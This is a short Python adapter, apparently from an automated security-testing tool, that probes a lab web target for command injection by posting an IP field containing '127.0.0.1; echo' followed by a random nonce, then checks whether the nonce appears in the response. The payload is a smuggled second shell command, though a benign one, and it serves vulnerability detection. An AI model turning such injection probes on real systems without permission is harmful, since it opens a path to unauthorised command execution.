"""Bounded command-injection probe for lab web targets.

Claim only: a benign echo nonce appended after a shell separator. The
independent corroborator uses a different separator and fresh nonce.
"""
from __future__ import annotations

from dataclasses import dataclass
from uuid import uuid4

from core.knowledge_base.models import AttackStep, Evidence

EXEC_PATH = "vulnerabilities/exec/"


@dataclass
class CmdiAdapter:
    session: object
    name: str = "cmdi_probe"

    def run(self, step: AttackStep) -> Evidence:
        nonce = f"AEGIS-{uuid4().hex[:8]}"
        html = self.session.post(
            EXEC_PATH,
            {"ip": f"127.0.0.1; echo {nonce}", "submit": "Submit"},
        )
        observed = nonce in html
        return Evidence(
            "cmdi_probe",
            f"echo nonce {'observed' if observed else 'not observed'} "
            f"via semicolon separator",
            self.name,
        )
